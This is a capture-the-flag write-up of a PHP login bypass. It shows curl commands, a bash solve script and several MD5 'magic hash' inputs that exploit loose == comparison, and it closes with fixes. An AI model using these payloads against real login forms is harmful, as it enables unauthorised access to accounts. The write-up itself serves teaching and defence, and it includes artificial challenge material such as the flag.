# Php Login

- **Category:** web
- **Event:** Shaastra
- **Points:** 153 (12 solves)
- **Author:** K Teja

## Challenge

> SHAASTRA LEGACY VAULT — Authentication Node v0.9.4. The system status banner brags that encryption is MD5. Maybe that's not just a joke.
>
> http://34.14.161.157:8084
>
> Flag format: `Shaastra{...}`

The target is a single login page ("SHAASTRA LEGACY VAULT, Authentication Node v0.9.4") exposing one form that POSTs a single field, `password`. No source code is provided; the only artifacts are the served HTML page and the responses it returns to submitted passwords.

## TL;DR

The backend compares `md5($password)` against a stored hash using PHP's loose `==` operator. The stored hash is a "magic hash" of the form `0e[digits]`, which PHP coerces to the number 0 in scientific notation. Submitting `password=240610708` — whose MD5 digest is also a `0e...` magic hash — makes PHP evaluate `0 == 0` as true, unlocking the vault and revealing the flag.

## Solution

### 1. Recon the authentication node

Fetching the page reveals a themed "SHAASTRA LEGACY VAULT" login form with a single `password` field submitted via POST. The response headers confirm a PHP backend (`X-Powered-By: PHP/8.6.1` on `Apache/2.4.72`).

![step](img/01-recon.png)

```bash
curl -s -i http://34.14.161.157:8084/
```

### 2. Identify the vulnerability hint

The HTML contains a debug panel with a telling developer comment and a status banner. The comment admits the "system hash is currently set to figure it out" and that it should move to bcrypt, while the banner brags `ENCRYPTION: MD5 (DEPRECATED)`. Advertising MD5 together with an unspecified stored hash strongly suggests a PHP loose-comparison ("magic hash") type-juggling flaw.

![step](img/02-vuln-hint.png)

```bash
curl -s http://34.14.161.157:8084/ | grep -iE "Dev Note|ENCRYPTION|password"
```

### 3. Confirm normal failure (Access Denied)

Submitting an ordinary wrong password returns `Access Denied! Incorrect password.`, establishing the baseline negative response.

![step](img/03-denied.png)

```bash
curl -s -d "password=wrongpassword" http://34.14.161.157:8084/
```

### 4. Exploit the magic hash and capture the flag

The password `240610708` has the MD5 digest `0e462097431906509019562988736854`. Because the stored hash is also a `0e`-prefixed magic hash and the comparison uses `==`, PHP interprets both operands as the number `0` (`0 * 10^n`). The comparison `0 == 0` is true, so the vault grants access and returns the flag.

![step](img/04-flag.png)

```bash
curl -s -d "password=240610708" http://34.14.161.157:8084/
```

### 5. Prove the MD5 magic-hash behaviour

The underlying coercion can be reproduced locally: `md5("240610708")` yields the magic-hash string `0e462097431906509019562988736854`, and PHP's loose comparison of two distinct `0e...` strings evaluates to `true`.

![step](img/05-md5proof.png)

```bash
php -r 'var_dump(md5("240610708")); var_dump(md5("240610708") == "0e462097431906509019562988736854");'
```

## Exploit / solve script

The entire solve is a single request:

```bash
curl -s -d "password=240610708" http://34.14.161.157:8084/
```

A slightly more complete version that extracts only the flag:

```bash
#!/usr/bin/env bash
# PHP MD5 magic-hash type-juggling login bypass
TARGET="http://34.14.161.157:8084/"
# 240610708 -> md5 = 0e462097431906509019562988736854 (magic hash, coerces to 0)
curl -s -d "password=240610708" "$TARGET" | grep -oE 'Shaastra\{[^}]+\}'
```

Any value whose MD5 digest is a `0e[0-9]+` magic hash works equally well (e.g. `QNKCDZO`, `aabg7XSs`, `aabC9RqS`).

## Flag

```
Shaastra{w0w_u_g03_y03r_a45w3r}
```

## Takeaways

**PHP `==` type juggling.** When PHP compares two values with the loose `==` operator, it first attempts to coerce them to a common type. Two strings that both *look like* numbers are compared numerically rather than character-by-character. A string of the form `0e` followed only by digits is read as "0 raised through scientific notation" — that is, `0 × 10^n`, which is always `0`. Therefore any two such `0e...` strings are considered numerically equal (`0 == 0`), even though they are completely different strings.

**MD5 magic hashes.** A "magic hash" is an input whose hash digest happens to match the pattern `^0e\d+$`. The classic example is the string `240610708`, whose MD5 is `0e462097431906509019562988736854`. If an application stores such a hash and checks it with `md5($input) == $stored`, an attacker can authenticate by supplying *any* input that also hashes to a `0e...` value — no knowledge of the real password is required. This is exactly the flaw exploited here: the vault's stored hash was a magic hash, and the loose comparison treated our crafted input's `0e...` digest as equal to it.

**The fix.** The vulnerability disappears when the comparison stops coercing types:

- Use strict comparison: `md5($input) === $stored` compares both type and value, so two different strings are never equal regardless of their numeric appearance.
- Compare hashes with `hash_equals($stored, md5($input))`, which performs a constant-time, type-safe string comparison (also mitigating timing side channels).
- Stop using MD5 for password verification entirely. Use `password_hash()` with `PASSWORD_BCRYPT` (or Argon2) to store credentials and `password_verify()` to check them. These use salted, slow, purpose-built algorithms and return strict booleans, eliminating both the magic-hash class of bugs and offline brute-forcing of fast digests.
